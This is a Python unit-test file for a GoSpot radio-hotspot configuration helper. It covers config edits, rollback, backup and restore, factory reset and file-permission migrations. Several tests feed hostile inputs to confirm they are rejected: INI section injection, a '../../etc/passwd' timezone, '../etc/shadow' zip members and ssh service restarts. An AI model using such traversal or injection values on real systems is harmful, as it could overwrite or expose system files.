import importlib.machinery
import importlib.util
import json
import os
from pathlib import Path
import stat
import tempfile
import unittest

ROOT = Path(__file__).resolve().parents[2]
TMP = Path(tempfile.mkdtemp())
conf = (ROOT / "dashboard" / "gospot.conf").read_text()
lines = []
for line in conf.splitlines():
    key = line.partition("=")[0]
    if key.startswith(("CONF_", "FLAG_")) or key in ("DASHBOARD_STATE_DIR", "MARKER_MMDVMHOST", "MARKER_DSTARREPEATER", "HOSTNAME_FILE",
                                          "WPA_SUPPLICANT_CONF", "CRONTAB_FILE", "GOSPOT_HOSTS_DIR",
                                          "BM_API_KEY_FILE", "DAPNET_API_KEY_FILE", "TGIF_API_KEY_FILE",
                                          "HOSTS_FILE", "HOSTAPD_CONF", "HOSTAP_OFF_FLAG", "GOSPOT_UPNP_SCRIPT",
                                          "WIZARD_CONFIG_DIR", "DHCPCD_CONF", "GOSPOT_CSS_FILE", "RADIO_SHARE_DIR",
                                          "GOSPOT_LOG_DIR"):
        line = f"{key}={TMP / key.lower()}"
    lines.append(line)
settings = TMP / "gospot.conf"
import pwd
lines = [l if not l.startswith("DASHBOARD_ADMIN_USER=") else "DASHBOARD_ADMIN_USER=" + pwd.getpwuid(os.geteuid()).pw_name for l in lines]
settings.write_text("\n".join(lines) + "\n")
os.chmod(settings, 0o644)
os.environ["GOSPOT_SETTINGS"] = str(settings)
loader = importlib.machinery.SourceFileLoader("configure_helper", str(Path(__file__).with_name("gospot-configure")))
helper = importlib.util.module_from_spec(importlib.util.spec_from_loader(loader.name, loader))
loader.exec_module(helper)

HOST = """[General]
Callsign=M0ABC
# keep this comment
Id=1234567

[DMR]
Enable=1
ColorCode=1
"""
FLAT = "gatewayCallsign=M0ABC\nircddbPassword=secret\n"


class ConfigureTest(unittest.TestCase):
    def setUp(self):
        for p in TMP.glob("conf_*"):
            p.unlink()
        helper.FILES["mmdvmhost"].write_text(HOST)
        os.chmod(helper.FILES["mmdvmhost"], 0o640)
        helper.FILES["ircddbgateway"].write_text(FLAT)
        for m in helper.MARKERS.values():
            m.unlink(missing_ok=True)
        self.calls = []

    def run_apply(self, changes, restart=(), revision=None):
        state = helper.read()
        req = {"revision": revision or state["revision"], "changes": changes, "restart": list(restart)}
        return helper.apply(req, run=lambda *a: self.calls.append(a), is_loaded=lambda u: True)

    def test_read(self):
        state = helper.read()
        self.assertEqual(state["files"]["mmdvmhost"]["General"]["Id"], "1234567")
        self.assertEqual(state["files"]["ircddbgateway"][""]["gatewayCallsign"], "M0ABC")
        self.assertNotIn("ysfgateway", state["files"])
        self.assertEqual(state["layout"]["mmdvmhost"], [["General", [["Callsign", "M0ABC"], ["Id", "1234567"]]], ["DMR", [["Enable", "1"], ["ColorCode", "1"]]]])
        self.assertEqual(state["layout"]["ircddbgateway"], [["", [["gatewayCallsign", "M0ABC"], ["ircddbPassword", "secret"]]]])

    def test_apply_keeps_comments_and_mode(self):
        out = self.run_apply({"mmdvmhost": {"DMR": {"ColorCode": "7"}, "General": {"Duplex": "0"}, "Info": {"RXFrequency": "433800000"}},
                              "ircddbgateway": {"": {"gatewayCallsign": "M0XYZ"}}}, restart=["mmdvmhost.service"])
        text = helper.FILES["mmdvmhost"].read_text()
        self.assertIn("# keep this comment", text)
        self.assertIn("ColorCode=7", text)
        self.assertIn("Id=1234567\nDuplex=0\n", text)
        self.assertTrue(text.endswith("[Info]\nRXFrequency=433800000\n"))
        self.assertEqual(oct(helper.FILES["mmdvmhost"].stat().st_mode & 0o777), "0o640")
        self.assertEqual(helper.FILES["ircddbgateway"].read_text(), "gatewayCallsign=M0XYZ\nircddbPassword=secret\n")
        self.assertEqual(self.calls, [("restart", "mmdvmhost.service")])
        self.assertEqual(out["changed"], ["ircddbgateway", "mmdvmhost"])

    def test_rejects(self):
        for changes, restart in (
            ({"mmdvmhost": {"DMR": {"ColorCode": "1\n[Evil]"}}}, []),
            ({"mmdvmhost": {"DMR]\n[X": {"A": "1"}}}, []),
            ({"passwd": {"x": {"y": "z"}}}, []),
            ({"ysfgateway": {"General": {"Callsign": "X"}}}, []),
            ({}, ["ssh.service"]),
        ):
            with self.assertRaises(helper.Error):
                self.run_apply(changes, restart)
        self.assertEqual(helper.FILES["mmdvmhost"].read_text(), HOST)
        with self.assertRaises(helper.Stale):
            self.run_apply({"mmdvmhost": {"DMR": {"ColorCode": "2"}}}, revision="0" * 64)

    def test_rollback_on_restart_failure(self):
        def fail(*a):
            self.calls.append(a)
            if len(self.calls) == 1:
                raise RuntimeError("unit failed")
        state = helper.read()
        with self.assertRaises(helper.Error):
            helper.apply({"revision": state["revision"], "changes": {"mmdvmhost": {"DMR": {"ColorCode": "9"}}},
                          "restart": ["mmdvmhost.service"]}, run=fail, is_loaded=lambda u: True)
        self.assertEqual(helper.FILES["mmdvmhost"].read_text(), HOST)
        self.assertEqual(self.calls, [("restart", "mmdvmhost.service"), ("restart", "mmdvmhost.service")])

    def test_apply_enables_the_radio_units(self):
        # Issue #30: the first Apply that turns the radio on makes it start at
        # boot; only disabled units are enabled, after the restarts.
        state = helper.read()
        states = {"mmdvmhost.service": "disabled", "gospot-watchdog.service": "masked", "dmrgateway.service": "enabled"}
        out = helper.apply({"revision": state["revision"], "changes": {"mmdvmhost": {"DMR": {"ColorCode": "3"}}},
                            "restart": ["dmrgateway.service", "mmdvmhost.service"],
                            "enable": ["mmdvmhost.service", "gospot-watchdog.service", "dmrgateway.service"]},
                           run=lambda *a: self.calls.append(a), is_loaded=lambda u: True, enable_state=states.get)
        self.assertEqual(self.calls, [("restart", "dmrgateway.service"), ("restart", "mmdvmhost.service"),
                                      ("enable", "mmdvmhost.service")])
        self.assertEqual(out["enabled"], ["mmdvmhost.service"])
        self.calls.clear()
        state = helper.read()
        out = helper.apply({"revision": state["revision"], "changes": {"mmdvmhost": {"DMR": {"ColorCode": "4"}}},
                            "restart": ["mmdvmhost.service"], "enable": ["mmdvmhost.service"]},
                           run=lambda *a: self.calls.append(a), is_loaded=lambda u: u != "mmdvmhost.service",
                           enable_state=lambda u: "disabled")
        self.assertEqual(self.calls, [])  # not installed: neither restarted nor enabled
        self.assertNotIn("enabled", out)
        with self.assertRaises(helper.Error):
            helper.apply({"revision": helper.read()["revision"], "enable": ["sshd.service"]},
                         run=lambda *a: self.calls.append(a), is_loaded=lambda u: True, enable_state=lambda u: "disabled")

    def test_rollback_on_enable_failure(self):
        def fail(*a):
            self.calls.append(a)
            if a[0] == "enable":
                raise RuntimeError("enable failed")
        state = helper.read()
        with self.assertRaises(helper.Error):
            helper.apply({"revision": state["revision"], "changes": {"mmdvmhost": {"DMR": {"ColorCode": "9"}}},
                          "restart": ["mmdvmhost.service"], "enable": ["mmdvmhost.service"]},
                         run=fail, is_loaded=lambda u: True, enable_state=lambda u: "disabled")
        self.assertEqual(helper.FILES["mmdvmhost"].read_text(), HOST)
        self.assertEqual(self.calls, [("restart", "mmdvmhost.service"), ("enable", "mmdvmhost.service"),
                                      ("restart", "mmdvmhost.service")])

    def test_controller_switch_keeps_marker(self):
        helper.MARKERS["mmdvmhost"].write_text("[Modem]\nHardware=zumspotusb\n")
        state = helper.read()
        helper.apply({"revision": state["revision"], "system": {"controller": "dstarrepeater"}}, run=lambda *a: None, is_loaded=lambda u: True)
        self.assertFalse(helper.MARKERS["mmdvmhost"].exists())
        self.assertEqual(helper.MARKERS["dstarrepeater"].read_text(), "[Modem]\nHardware=zumspotusb\n")
        helper.MARKERS["dstarrepeater"].unlink()
        # No marker at all (issue #28): the chosen one is created with no modem.
        state = helper.read()
        helper.apply({"revision": state["revision"], "system": {"controller": "mmdvmhost"}}, run=lambda *a: None, is_loaded=lambda u: True)
        self.assertEqual(helper.MARKERS["mmdvmhost"].read_text(), "[Modem]\nHardware=\n")
        # SEC-01: a new marker is RADIO_CONFIG_MODE (the running user's group in tests).
        self.assertEqual(stat.S_IMODE(helper.MARKERS["mmdvmhost"].stat().st_mode), 0o640)
        self.assertFalse(helper.MARKERS["dstarrepeater"].exists())
        helper.MARKERS["mmdvmhost"].unlink()


class SystemOpsTest(unittest.TestCase):
    def apply(self, system, restart=(), loaded=lambda u: True):
        state = helper.read()
        calls = []
        helper.apply({"revision": state["revision"], "system": system, "restart": list(restart)},
                     run=lambda *a: calls.append(a), is_loaded=loaded)
        return calls

    def test_modem_autoap_psk_upnp(self):
        helper.MARKERS["mmdvmhost"].write_text("")
        helper.MARKERS["dstarrepeater"].unlink(missing_ok=True)
        helper.HOSTAPD.write_text("interface=wlan0\nssid=pi-star\nwpa_passphrase=raspberry\n")
        helper.UPNP.write_text("#!/bin/bash\n\t$DAEMON_PATH$DAEMON -a $ipVar 80 80 TCP\n\t$DAEMON_PATH$DAEMON -a $ipVar 22 22 TCP\n")
        helper.CRONTAB.write_text("*/5 *\t* * *\troot\t/usr/local/sbin/gospot-upnp.service start > /dev/null 2>&1 &\n")
        self.apply({"modem": {"Hardware": "zumspotusb"}, "autoap": "off", "autoap_psk": "newsecret1",
                    "upnp": "off", "upnp_ports": {"80": "on", "22": "off"}})
        self.assertEqual(helper.MARKERS["mmdvmhost"].read_text(), "[Modem]\nHardware=zumspotusb\n")
        self.assertTrue(helper.HOSTAP_OFF.exists())
        self.assertIn("wpa_passphrase=newsecret1\n", helper.HOSTAPD.read_text())
        self.assertIn("\t$DAEMON_PATH$DAEMON -a $ipVar 80 80 TCP", helper.UPNP.read_text())
        self.assertIn("#\t$DAEMON_PATH$DAEMON -a $ipVar 22 22 TCP", helper.UPNP.read_text())
        self.assertTrue(helper.CRONTAB.read_text().startswith("#*/5"))
        self.apply({"autoap": "on", "upnp": "on", "upnp_ports": {"22": "on"}})
        self.assertFalse(helper.HOSTAP_OFF.exists())
        self.assertTrue(helper.CRONTAB.read_text().startswith("*/5"))
        self.assertNotIn("#\t$DAEMON", helper.UPNP.read_text())
        helper.MARKERS["mmdvmhost"].unlink()

    def test_modem_ini_flags_and_every_matching_line(self):
        helper.MARKERS["mmdvmhost"].write_text("[Modem]\nHardware=zum\n[BrandMeister]\nPassword=\"old\"\n[TGIF]\nPassword=\"t\"\n")
        helper.MARKERS["dstarrepeater"].unlink(missing_ok=True)
        self.apply({"modem_ini": {"BrandMeister": {"Password": '"n3w"'}, "TGIF": {"Password": None}}})
        self.assertEqual(helper.MARKERS["mmdvmhost"].read_text(), '[Modem]\nHardware=zum\n[BrandMeister]\nPassword="n3w"\n[TGIF]\n')
        for f in helper.FLAGS.values():
            f.unlink(missing_ok=True)
        helper.FLAGS["hostfiles-ysfupper"].write_text("")
        self.apply({"timeserver_announce": "off", "hostfiles_nodextra": "on", "hostfiles_ysfupper": "off"})
        self.assertTrue(helper.FLAGS["timeserver-disable"].exists())
        self.assertTrue(helper.FLAGS["hostfiles-nodextra"].exists())
        self.assertFalse(helper.FLAGS["hostfiles-ysfupper"].exists())
        self.assertEqual(helper.read()["system"]["markers"]["timeserver-disable"], "")
        self.assertIsNone(helper.read()["system"]["markers"]["hostfiles-ysfupper"])
        self.apply({"timeserver_announce": "on", "hostfiles_nodextra": "off"})
        self.assertFalse(helper.FLAGS["timeserver-disable"].exists() or helper.FLAGS["hostfiles-nodextra"].exists())
        # the classic sed toggles every matching line, not only the first
        helper.UPNP.write_text("\t$DAEMON -a $ipVar 22 22 TCP\n\t$DAEMON -a $ipVar 22 22 UDP\n")
        self.apply({"upnp_ports": {"22": "off"}})
        self.assertEqual(helper.UPNP.read_text(), "#\t$DAEMON -a $ipVar 22 22 TCP\n#\t$DAEMON -a $ipVar 22 22 UDP\n")
        for system in ({"modem_ini": {"Modem": {"Hardware": "x"}}}, {"modem_ini": {"TGIF": {"Password": "a\nb"}}},
                       {"timeserver_announce": "maybe"}, {"hostfiles_ysfupper": "on"}):
            with self.assertRaises(helper.Error, msg=str(system)):
                self.apply(system)
        helper.MARKERS["mmdvmhost"].unlink()

    def test_rejects_unknown_or_bad_ops(self):
        for system in ({"reboot": True}, {"autoap_psk": "short"}, {"password": "a:b"}, {"modem": {"Hardware": "x\ny"}},
                       {"upnp_ports": {"8080": "on"}}, {"hostname": "Bad_Host"}, {"timezone": "../../etc/passwd"}):
            with self.assertRaises(helper.Error, msg=str(system)):
                self.apply(system)

    def test_not_installed_units_are_skipped(self):
        calls = self.apply({}, restart=["mmdvmhost.service", "ircddbgateway.service"], loaded=lambda u: u == "mmdvmhost.service")
        self.assertEqual(calls, [("restart", "mmdvmhost.service")])

    def test_password(self):
        (helper.WIZARD_DIR).mkdir(exist_ok=True)
        ran = []
        orig = helper.subprocess.run
        helper.subprocess.run = lambda args, **kw: ran.append(args)
        saved_user = helper.LINUX_USER
        helper.LINUX_USER = "no-such-user-gospot"
        try:
            self.apply({"password": "s3cret pass"})
        finally:
            helper.subprocess.run = orig
            helper.LINUX_USER = saved_user
        self.assertEqual((helper.WIZARD_DIR / "admin-password").read_text(), "s3cret pass\n")
        self.assertEqual(oct((helper.WIZARD_DIR / "admin-password").stat().st_mode & 0o777), "0o600")
        self.assertEqual([a[0] for a in ran], ["/usr/bin/systemd-run"])


class BackupTest(unittest.TestCase):
    def setUp(self):
        helper.FILES["mmdvmhost"].write_text(HOST)
        helper.FILES["dmrgateway"].write_text("[General]\nId=1\n")
        helper.MARKERS["mmdvmhost"].write_text("[Modem]\nHardware=zum\n")
        helper.MARKERS["dstarrepeater"].unlink(missing_ok=True)
        helper.HOSTNAME.write_text("gospot3\n")
        helper.FILES["ircddbgateway"].write_text(FLAT)
        Path(_settings_path("DHCPCD_CONF")).write_text("interface eth0\n#static ip_address=1.2.3.4/24\n")

    def names(self, blob):
        import io, zipfile
        return sorted(zipfile.ZipFile(io.BytesIO(blob)).namelist())

    def test_backup_lists_classic_names(self):
        names = self.names(helper.backup())
        for n in ("mmdvmhost", "dmrgateway", "dstar-radio.mmdvmhost", "hostname", "ircddbgateway"):
            self.assertIn(n, names)
        self.assertNotIn("dhcpcd.conf", names)  # no active static address
        Path(_settings_path("DHCPCD_CONF")).write_text("interface eth0\nstatic ip_address=1.2.3.4/24\n")
        self.assertIn("dhcpcd.conf", self.names(helper.backup()))

    def test_round_trip_and_rollback(self):
        import io, zipfile
        blob = helper.backup()
        helper.FILES["mmdvmhost"].write_text("[General]\nCallsign=CHANGED\n")
        helper.MARKERS["mmdvmhost"].unlink()
        helper.MARKERS["dstarrepeater"].write_text("")
        calls = []
        os.chmod(helper.FILES["mmdvmhost"], 0o644)
        out = helper.restore(blob, run=lambda *a: calls.append(a), is_loaded=lambda u: u in ("mmdvmhost.service", "dmrgateway.service"))
        self.assertTrue(out["ok"], out)
        self.assertEqual(helper.FILES["mmdvmhost"].read_text(), HOST)
        # SEC-01: restored radio configurations and markers are RADIO_CONFIG_MODE, the
        # other files keep their classic modes.
        for p in (helper.FILES["mmdvmhost"], helper.FILES["dmrgateway"], helper.MARKERS["mmdvmhost"]):
            self.assertEqual(stat.S_IMODE(p.stat().st_mode), 0o640, p)
        self.assertEqual(stat.S_IMODE(helper.HOSTNAME.stat().st_mode), 0o644)
        self.assertEqual(helper.MARKERS["mmdvmhost"].read_text(), "[Modem]\nHardware=zum\n")
        self.assertFalse(helper.MARKERS["dstarrepeater"].exists())
        self.assertEqual(calls, [("restart", "dmrgateway.service"), ("restart", "mmdvmhost.service")])
        # a failing restart puts the previous files back
        helper.FILES["mmdvmhost"].write_text("[General]\nCallsign=KEEP\n")
        def fail(*a):
            raise RuntimeError("down")
        out = helper.restore(blob, run=fail, is_loaded=lambda u: u == "mmdvmhost.service")
        self.assertFalse(out["ok"])
        self.assertEqual(helper.FILES["mmdvmhost"].read_text(), "[General]\nCallsign=KEEP\n")
        self.assertTrue(helper.MARKERS["mmdvmhost"].exists())

    def test_backup_uses_gospot_member_names(self):
        helper.CSS_FILE.write_text("[Background]\nPage=111111\n")
        helper.FILES["gospot-remote"].write_text("[enable]\nenabled=false\n")
        names = self.names(helper.backup())
        self.assertIn("gospot-css.ini", names)
        self.assertIn("gospot-remote", names)
        self.assertFalse([n for n in names if "pistar" in n], names)

    def test_classic_member_names_restore_under_gospot_paths(self):
        import io, zipfile
        def zipped(*members):
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w") as z:
                for k, v in members:
                    z.writestr(k, v)
            return buf.getvalue()
        helper.CSS_FILE.unlink(missing_ok=True)
        helper.FILES["gospot-remote"].unlink(missing_ok=True)
        classic = zipped(("pistar-css.ini", "[Background]\nPage=222222\n"), ("pistar-remote", "[enable]\nenabled=true\n"),
                         ("mmdvmhost", HOST))
        out = helper.restore(classic, run=lambda *a: None, is_loaded=lambda u: False)
        self.assertTrue(out["ok"], out)
        self.assertIn("(3 files)", out["output"][0])
        self.assertEqual(helper.CSS_FILE.read_text(), "[Background]\nPage=222222\n")
        self.assertEqual(helper.FILES["gospot-remote"].read_text(), "[enable]\nenabled=true\n")
        self.assertFalse([p for p in TMP.rglob("*pistar*")])
        # A GoSpot-named member wins over its classic name, in either order.
        for members in ((("pistar-css.ini", "[Background]\nPage=333333\n"), ("gospot-css.ini", "[Background]\nPage=444444\n")),
                        (("gospot-css.ini", "[Background]\nPage=444444\n"), ("pistar-css.ini", "[Background]\nPage=333333\n"))):
            out = helper.restore(zipped(*members), run=lambda *a: None, is_loaded=lambda u: False)
            self.assertTrue(out["ok"], out)
            self.assertEqual(helper.CSS_FILE.read_text(), "[Background]\nPage=444444\n")
            self.assertIn("(1 files)", out["output"][0])

    def test_classic_archive_and_refusals(self):
        import io, zipfile
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("mmdvmhost", "[General]\nCallsign=OLD\n")
            z.writestr("config.php", "<?php date_default_timezone_set('Etc/UTC'); ?>")
            z.writestr("ircddblocal.php", "<?php $callsign='X'; ?>")
        orig = helper.subprocess.run
        ran = []
        helper.subprocess.run = lambda args, **kw: ran.append(args)
        try:
            out = helper.restore(buf.getvalue(), run=lambda *a: None, is_loaded=lambda u: False)
        finally:
            helper.subprocess.run = orig
        self.assertTrue(out["ok"], out)
        self.assertEqual(helper.FILES["mmdvmhost"].read_text(), "[General]\nCallsign=OLD\n")
        self.assertEqual(ran, [["/usr/bin/timedatectl", "set-timezone", "Etc/UTC"]])
        self.assertFalse(any(p.suffix == ".php" for p in TMP.iterdir()))
        for bad in ({"../etc/shadow": "x"}, {".hidden": "x"}, {"unknown.txt": "x"}):
            b = io.BytesIO()
            with zipfile.ZipFile(b, "w") as z:
                for k, v in bad.items():
                    z.writestr(k, v)
            self.assertFalse(helper.restore(b.getvalue(), run=lambda *a: None, is_loaded=lambda u: False)["ok"])
        self.assertFalse(helper.restore(b"not a zip", run=lambda *a: None)["ok"])
        self.assertFalse(helper.restore(b"", run=lambda *a: None)["ok"])


class CssToolTest(unittest.TestCase):
    def setUp(self):
        helper.CSS_FILE.unlink(missing_ok=True)

    def rev(self):
        return helper.css_current()[2]

    def test_first_save_writes_defaults_with_edits(self):
        out = helper.css_write({"revision": self.rev(), "values": {"Background": {"Banners": "0000ff"}, "BannerH1": {"Enabled": "1", "Text": ""}}})
        self.assertEqual(out, {"ok": True})
        text = helper.CSS_FILE.read_text()
        self.assertTrue(text.startswith("[Background]\nPage=edf0f5\nContent=ffffff\nBanners=0000ff\n\n[Text]\n"), text)
        self.assertIn("[BannerH1]\nEnabled=1\nText=none\n", text)
        self.assertIn("[BannerExtText]\nEnabled=0\nText=Some long text entry\n", text)
        self.assertTrue(text.endswith("[Lookup]\nService=RadioID\n\n"))
        self.assertEqual(stat.S_IMODE(helper.CSS_FILE.stat().st_mode), 0o644)

    def test_known_keys_only_stale_and_reset(self):
        helper.CSS_FILE.write_text("[Background]\nPage=111111\n[Lookup]\nService=QRZ\npopupWidth=500\n")
        for bad in ({"Evil": {"x": "1"}}, {"Background": {"Script": "x"}}, {"Background": {"Page": "a\nb"}}):
            with self.assertRaises(helper.Error, msg=str(bad)):
                helper.css_write({"revision": self.rev(), "values": bad})
        with self.assertRaises(helper.Stale):
            helper.css_write({"revision": "0" * 64, "values": {}})
        helper.css_write({"revision": self.rev(), "values": {"Lookup": {"Service": "RadioID"}}})
        self.assertEqual(helper.CSS_FILE.read_text(), "[Background]\nPage=111111\n\n[Lookup]\nService=RadioID\n\n")
        with self.assertRaises(helper.Stale):
            helper.css_reset({"revision": "0" * 64})
        self.assertTrue(helper.CSS_FILE.exists())
        helper.css_reset({"revision": self.rev()})
        self.assertFalse(helper.CSS_FILE.exists())


class FactoryResetTest(unittest.TestCase):
    def test_restores_defaults_removes_markers_keeps_owner(self):
        import io, zipfile
        helper.RADIO_SHARE.mkdir(exist_ok=True)
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("mmdvmhost", "[General]\nCallsign=M1ABC\n")
            z.writestr("ysfgateway", "[General]\nCallsign=M1ABC\n")
            # The packaged zip carries GoSpot names (radio/gospot-clean-zip).
            z.writestr("gospot-remote", "# GoSpot Remote config file\n[enable]\nenabled=false\n")
            z.writestr("not-a-config", "x")
        (helper.RADIO_SHARE / "config_clean.zip").write_bytes(buf.getvalue())
        helper.FILES["mmdvmhost"].write_text("[General]\nCallsign=UT3UDX\n")
        os.chmod(helper.FILES["mmdvmhost"], 0o640)
        helper.FILES["ysfgateway"].unlink(missing_ok=True)
        helper.MARKERS["mmdvmhost"].write_text("[Modem]\nHardware=zum\n")
        helper.CSS_FILE.write_text("[Background]\n")
        with self.assertRaises(helper.Error):
            helper.factory_reset({"confirm": "reset"}, run=lambda *a: None, is_loaded=lambda u: True)
        self.assertEqual(helper.FILES["mmdvmhost"].read_text(), "[General]\nCallsign=UT3UDX\n")
        calls = []
        out = helper.factory_reset({"confirm": "RESET"}, run=lambda *a: calls.append(a),
                                   is_loaded=lambda u: u in ("mmdvmhost.service", "dmrgateway.service"))
        self.assertTrue(out["ok"])
        self.assertEqual(helper.FILES["mmdvmhost"].read_text(), "[General]\nCallsign=M1ABC\n")
        self.assertEqual(stat.S_IMODE(helper.FILES["mmdvmhost"].stat().st_mode), 0o640)
        self.assertEqual(helper.FILES["ysfgateway"].read_text(), "[General]\nCallsign=M1ABC\n")
        self.assertEqual(helper.FILES["gospot-remote"].read_text(), "# GoSpot Remote config file\n[enable]\nenabled=false\n")
        # Issue #28: the controller marker goes back to the fresh-install one:
        # MMDVMHost, no modem selected, RADIO_CONFIG_MODE (SEC-01); the CSS
        # override is gone. A missing configuration is created the same way.
        marker = helper.MARKERS["mmdvmhost"]
        self.assertEqual(marker.read_text(), "[Modem]\nHardware=\n")
        self.assertEqual(stat.S_IMODE(marker.stat().st_mode), 0o640)
        self.assertEqual(stat.S_IMODE(helper.FILES["ysfgateway"].stat().st_mode), 0o640)
        self.assertEqual((marker.stat().st_uid, marker.stat().st_gid), (os.geteuid(), os.getegid()))
        self.assertFalse(helper.MARKERS["dstarrepeater"].exists() or helper.CSS_FILE.exists())
        self.assertIn(f"Removed {marker}", out["output"])
        self.assertIn(f"Created {marker} (MMDVMHost, no modem selected)", out["output"])
        self.assertFalse((TMP / "not-a-config").exists())
        self.assertEqual(calls, [("restart", "dmrgateway.service"), ("restart", "mmdvmhost.service")])
        # The DStarRepeater controller (or no marker at all) ends the same way.
        for before in ("dstarrepeater", None):
            for m in helper.MARKERS.values():
                m.unlink(missing_ok=True)
            if before:
                helper.MARKERS[before].write_text("[Modem]\nHardware=dvap\n")
            self.assertTrue(helper.factory_reset({"confirm": "RESET"}, run=lambda *a: None, is_loaded=lambda u: False)["ok"])
            self.assertEqual(marker.read_text(), "[Modem]\nHardware=\n")
            self.assertFalse(helper.MARKERS["dstarrepeater"].exists())


class LogLevelsTest(unittest.TestCase):
    """Issue #26: the one-time migration the gospot postinst runs."""

    def setUp(self):
        self.log = Path(helper._SETTINGS["GOSPOT_LOG_DIR"])
        self.log.mkdir(exist_ok=True)
        helper.LOG_LEVELS_DONE.unlink(missing_ok=True)
        for name in ("ysfgateway", "p25gateway", "dmrgateway", "mmdvmhost", "dmr2ysf", "ysf2dmr", "ircddbgateway"):
            helper.FILES[name].unlink(missing_ok=True)

    def write(self, name, text, mode=0o644):
        helper.FILES[name].write_text(text)
        os.chmod(helper.FILES[name], mode)

    def test_once_and_only_what_writes_no_log(self):
        log = str(self.log)
        self.write("ysfgateway", f"[General]\nCallsign=M0ABC\n\n[Log]\nDisplayLevel=0\nFileLevel=0\nFilePath={log}\nFileRoot=YSFGateway\n\n[aprs.fi]\n", 0o640)
        self.write("p25gateway", f"[Log]\nFilePath={log}\nFileRoot=P25Gateway\n\n[Network]\nStatic=10200\n")
        keep = {"dmrgateway": f"[Log]\nFileLevel=2\nFilePath={log}\nFileRoot=DMRGateway\n",
                "mmdvmhost": "[Log]\nDisplayLevel=2\nMQTTLevel=0\n",  # upstream layout: journald
                "ircddbgateway": "gatewayCallsign=M0ABC\nlogEnabled=0\n"}
        for name, text in keep.items():
            self.write(name, text)
        self.write("dmr2ysf", "[Log]\nFileLevel=2\nFilePath=/nonexistent/old-log-dir\nFileRoot=DMR2YSF\n")
        calls = []
        out = helper.log_levels(run=lambda *a: calls.append(a), active=lambda u: u == "ysfgateway.service")
        self.assertEqual(helper.FILES["ysfgateway"].read_text(),
                         f"[General]\nCallsign=M0ABC\n\n[Log]\nDisplayLevel=0\nFileLevel=1\nFilePath={log}\nFileRoot=YSFGateway\n\n[aprs.fi]\n")
        self.assertEqual(stat.S_IMODE(helper.FILES["ysfgateway"].stat().st_mode), 0o640)
        self.assertEqual(helper.FILES["p25gateway"].read_text(),
                         f"[Log]\nFilePath={log}\nFileRoot=P25Gateway\nFileLevel=1\n\n[Network]\nStatic=10200\n")
        self.assertEqual(helper.FILES["dmr2ysf"].read_text(), f"[Log]\nFileLevel=2\nFilePath={log}\nFileRoot=DMR2YSF\n")
        for name, text in keep.items():
            self.assertEqual(helper.FILES[name].read_text(), text, name)
        self.assertEqual(calls, [("try-restart", "ysfgateway.service")])
        self.assertIn(f"gospot: {helper.FILES['ysfgateway']} [Log] FileLevel=0 -> 1, so it writes its log", out)
        self.assertIn(f"gospot: {helper.FILES['p25gateway']} [Log] FileLevel=(missing) -> 1, so it writes its log", out)
        self.assertIn("gospot: restarted ysfgateway.service", out)
        self.assertEqual(stat.S_IMODE(helper.LOG_LEVELS_DONE.stat().st_mode), 0o600)
        # Afterwards FileLevel=0 is the administrator's choice.
        self.write("ysfgateway", f"[Log]\nFileLevel=0\nFilePath={log}\n")
        calls.clear()
        self.assertEqual(helper.log_levels(run=lambda *a: calls.append(a), active=lambda u: True), [])
        self.assertEqual(helper.FILES["ysfgateway"].read_text(), f"[Log]\nFileLevel=0\nFilePath={log}\n")
        self.assertEqual(calls, [])

    def test_nothing_to_do_still_marks_and_journal_layout_is_left_alone(self):
        self.write("ysfgateway", f"[Log]\nFileLevel=0\nFilePath={self.log}\n")
        saved = helper._SETTINGS["RADIO_LOG_SOURCE"]
        helper._SETTINGS["RADIO_LOG_SOURCE"] = "journal"
        try:
            self.assertEqual(helper.log_levels(run=lambda *a: self.fail("restart"), active=lambda u: True), [])
        finally:
            helper._SETTINGS["RADIO_LOG_SOURCE"] = saved
        self.assertEqual(helper.FILES["ysfgateway"].read_text(), f"[Log]\nFileLevel=0\nFilePath={self.log}\n")
        self.assertEqual(helper.LOG_LEVELS_DONE.read_text(), "no change\n")
        # A failed restart is reported, not fatal, and the migration is done.
        helper.LOG_LEVELS_DONE.unlink()

        def fail(*a):
            raise RuntimeError("unit failed")
        out = helper.log_levels(run=fail, active=lambda u: True)
        self.assertIn("gospot: ysfgateway.service did not restart; restart it to apply the log level", out)
        self.assertTrue(helper.LOG_LEVELS_DONE.exists())


class RadioModesTest(unittest.TestCase):
    """SEC-01: the one-time migration the gospot postinst runs."""

    def setUp(self):
        helper.RADIO_MODES_DONE.unlink(missing_ok=True)
        for p in helper.RADIO_PATHS:
            if p.is_symlink() or p.exists():
                p.unlink()

    def test_once_and_only_world_readable_own_files(self):
        h = helper
        files = {h.FILES["mmdvmhost"]: 0o644, h.FILES["dmrgateway"]: 0o604, h.MARKERS["mmdvmhost"]: 0o644,
                 h.FILES["ysfgateway"]: 0o600, h.FILES["p25gateway"]: 0o640}
        for p, mode in files.items():
            p.write_text("[General]\nPassword=secret\n")
            os.chmod(p, mode)
        h.FILES["nxdngateway"].symlink_to(h.FILES["mmdvmhost"])
        out = h.radio_modes()
        for p in (h.FILES["mmdvmhost"], h.FILES["dmrgateway"], h.MARKERS["mmdvmhost"]):
            self.assertEqual(stat.S_IMODE(p.stat().st_mode), 0o640, p)
            self.assertIn(f"gospot: {p} {files[p]:04o} -> 0640 group {h.RADIO_GROUP}", out)
            self.assertEqual(p.read_text(), "[General]\nPassword=secret\n")
        self.assertEqual(stat.S_IMODE(h.FILES["ysfgateway"].stat().st_mode), 0o600)
        self.assertEqual(stat.S_IMODE(h.FILES["p25gateway"].stat().st_mode), 0o640)
        self.assertIn(f"gospot: {h.FILES['nxdngateway']} is not a regular file; left as it is", out)
        self.assertFalse(any("secret" in line for line in out))
        self.assertEqual(stat.S_IMODE(h.RADIO_MODES_DONE.stat().st_mode), 0o600)
        # Afterwards a world-readable file is the administrator's choice.
        os.chmod(h.FILES["mmdvmhost"], 0o644)
        self.assertEqual(h.radio_modes(), [])
        self.assertEqual(stat.S_IMODE(h.FILES["mmdvmhost"].stat().st_mode), 0o644)
        h.FILES["nxdngateway"].unlink()

    def test_nothing_to_do_still_marks(self):
        self.assertEqual(helper.radio_modes(), [])
        self.assertEqual(helper.RADIO_MODES_DONE.read_text(), "no change\n")

    def test_settings_cover_every_radio_file(self):
        conf = {k for k in helper._SETTINGS if k.startswith("CONF_")}
        self.assertEqual(len(conf), len({helper.setting_path(helper._SETTINGS, k) for k in conf}))
